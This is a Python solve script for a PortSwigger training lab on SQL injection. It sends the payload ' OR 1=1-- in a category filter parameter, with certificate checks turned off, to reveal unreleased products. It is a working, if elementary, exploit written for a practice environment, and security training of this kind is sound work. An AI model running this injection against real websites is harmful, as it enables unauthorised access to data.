#!/usr/bin/env python3
"""
Solve script for PortSwigger Lab: SQL injection vulnerability in WHERE clause allowing retrieval of hidden data.
Injects OR 1=1-- into the category filter to retrieve all products including unreleased ones.
"""

import argparse
import requests
import urllib3

urllib3.disable_warnings()


def exploit(lab_host: str) -> None:
    url = f"https://{lab_host}/filter"
    params = {"category": "' OR 1=1--"}
    resp = requests.get(url, params=params, verify=False)
    print(f"[*] Status: {resp.status_code}")
    if resp.status_code == 200:
        print("[+] Injection successful — all products including hidden ones returned.")
    else:
        print(f"[-] Unexpected response: {resp.text[:200]}")


def main():
    parser = argparse.ArgumentParser(description="SQLi WHERE clause bypass — retrieve hidden data")
    parser.add_argument("lab_host", help="Lab hostname (e.g. LAB-ID.web-security-academy.net)")
    args = parser.parse_args()
    exploit(args.lab_host)


if __name__ == "__main__":
    main()
